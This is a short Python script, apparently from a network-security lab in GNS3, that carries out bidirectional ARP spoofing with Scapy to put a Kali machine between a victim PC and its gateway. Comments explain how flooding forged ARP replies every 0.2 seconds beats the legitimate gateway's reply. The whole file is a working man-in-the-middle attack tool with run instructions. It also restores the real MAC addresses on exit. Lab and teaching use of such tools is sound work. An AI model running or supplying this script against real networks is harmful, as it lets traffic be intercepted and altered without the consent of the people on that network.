#!/usr/bin/env python3
# Bidirectional ARP spoofing with Scapy (MITM). FOR EXCLUSIVE USE in the isolated GNS3 lab.
#
# Why it exists (besides arpspoof): in the real run, arpspoof (1 packet every ~2 s)
# poisoned the switch but NEVER PC1. VPCS does not overwrite an ARP entry it already has:
# it only learns when the entry expires (every 120 s) and keeps the FIRST reply.
# arpspoof lost that race against the real gateway (0 of 5). By sending fake replies every
# 0.2 s, the attacker wins the race as soon as the entry expires.
#
# Run on Kali:        sudo python3 arp_mitm.py
# Stop:               Ctrl+C  (on exit it re-announces the real MACs to "heal" the tables)

import time
from scapy.all import ARP, Ether, sendp, getmacbyip, get_if_hwaddr

IFACE = "eth0"
VICTIM = "10.0.10.11"     # PC1  (victim)
GATEWAY = "10.0.10.1"      # switch SVI Vlan10
INTERVAL = 0.2            # seconds between bursts (5 per second)

my_mac = get_if_hwaddr(IFACE)
mac_victim = getmacbyip(VICTIM)    # PC1 real MAC (via legitimate ARP)
mac_gateway = getmacbyip(GATEWAY)    # gateway real MAC
print(f"[*] Kali {my_mac} | PC1 {mac_victim} | gateway {mac_gateway}")

# To PC1: "10.0.10.1 is at MY MAC"
to_victim = Ether(dst=mac_victim) / ARP(op=2, psrc=GATEWAY, hwsrc=my_mac, pdst=VICTIM, hwdst=mac_victim)
# To the gateway: "10.0.10.11 is at MY MAC"
to_gateway = Ether(dst=mac_gateway) / ARP(op=2, psrc=VICTIM, hwsrc=my_mac, pdst=GATEWAY, hwdst=mac_gateway)

sent = 0
try:
    while True:
        sendp([to_victim, to_gateway], iface=IFACE, verbose=False)
        sent += 2
        if sent % 50 == 0:
            print(f"[+] {sent} fake ARP replies sent")
        time.sleep(INTERVAL)
except KeyboardInterrupt:
    print("\n[*] Restoring ARP tables with the real MACs...")
    heal = [Ether(dst=mac_victim) / ARP(op=2, psrc=GATEWAY, hwsrc=mac_gateway, pdst=VICTIM, hwdst=mac_victim),
             Ether(dst=mac_gateway) / ARP(op=2, psrc=VICTIM, hwsrc=mac_victim, pdst=GATEWAY, hwdst=mac_gateway)]
    sendp(heal, iface=IFACE, count=5, inter=0.2, verbose=False)
    print("[*] Done.")
